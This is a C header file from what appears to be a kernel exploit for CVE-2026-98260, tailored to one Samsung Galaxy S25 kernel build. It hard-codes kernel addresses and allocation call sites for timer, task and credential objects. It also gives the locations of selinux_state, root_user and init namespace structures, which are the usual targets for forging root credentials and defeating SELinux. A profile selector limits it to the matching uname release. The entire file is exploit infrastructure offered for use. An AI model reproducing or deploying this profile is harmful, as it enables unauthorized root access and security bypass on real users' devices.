/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 * Adapted for the Samsung Galaxy S25 boot.img kernel by Shunyung Wang, 2026.
 */

/*
 * CVE-2026-98260 kernel profile for the kernel inside the S25 boot.img.
 *
 * Release : 6.6.127-android15-8-p51d15ae-abogkiS9380ZHSFDZL1-4k
 * Source  : S25/boot.img.lz4 -> boot.img (Android boot image v4, kernel at 0x1000)
 *
 * Values were derived from that image only:
 *   - kallsyms reconstructed from the image (kallsyms_extract.py)
 *   - BTF struct layouts read from the image (btf_offsets.py)
 *   - timer_site = do_timer_create+0xa4 (bl kmem_cache_alloc), return address
 *   - task_site  = dup_task_struct (bl kmem_cache_alloc_node), return address
 *   - cred_low21/cred_site = prepare_creds+0x20 (bl kmem_cache_alloc), return address
 *   - selinux_state / root_user / init_* = kallsyms link-time VAs
 *
 * The profile is a static adaptation of the S25 boot.img kernel.  It is
 * selected only for the exact uname release, so a different build refuses to
 * run.
 */
#ifndef CVE98260_KERNEL_PROFILE_H
#define CVE98260_KERNEL_PROFILE_H

#include <string.h>
#include <sys/utsname.h>

struct cve98260_profile {
    const char *release;
    const char *label;
    int verified;
    /* Boot-assigned trace event IDs.  Zero means "probe at runtime". */
    unsigned trace_kmem_alloc;
    unsigned trace_kmalloc;
    unsigned trace_mm_page_free;
    unsigned trace_mm_page_alloc;
    unsigned long long timer_site;
    unsigned long long timer_low21;
    unsigned long long task_site;
    unsigned long long task_low21;
    unsigned long long cred_low21;
    unsigned long long cred_site;
    unsigned long long selinux_state;
    unsigned long long root_user;
    unsigned long long init_user_ns;
    unsigned long long init_groups;
    unsigned long long init_ucounts;
};

/* sizeof(struct k_itimer) on the S25 boot.img kernel (6.6.127). */
#ifndef CVE98260_TIMER_ALLOC
#define CVE98260_TIMER_ALLOC 0x108ULL
#endif

static const struct cve98260_profile cve98260_profiles[] = {
    {
        "6.6.127-android15-8-p51d15ae-abogkiS9380ZHSFDZL1-4k",
        "S25 boot.img 6.6.127-android15-8 (static adaptation by Shunyung Wang)",
        0,
        0, 0, 0, 0,
        0xffffffc080196accULL, 0x196accULL,
        0xffffffc0800acc74ULL, 0x0acc74ULL,
        0x0e49c8ULL,
        0xffffffc0800e49c8ULL,
        0xffffffc0825a0810ULL,
        0xffffffc08235f220ULL,
        0xffffffc08235ef90ULL,
        0xffffffc082360780ULL,
        0xffffffc082360d18ULL,
    },
};

static const struct cve98260_profile *cve98260_active_profile;

static const struct cve98260_profile *cve98260_profile_select(void)
{
    struct utsname u;
    size_t i;

    if (uname(&u) != 0)
        return NULL;
    for (i = 0; i < sizeof(cve98260_profiles) / sizeof(cve98260_profiles[0]); i++)
        if (!strcmp(u.release, cve98260_profiles[i].release))
            return &cve98260_profiles[i];
    return NULL;
}

#endif /* CVE98260_KERNEL_PROFILE_H */
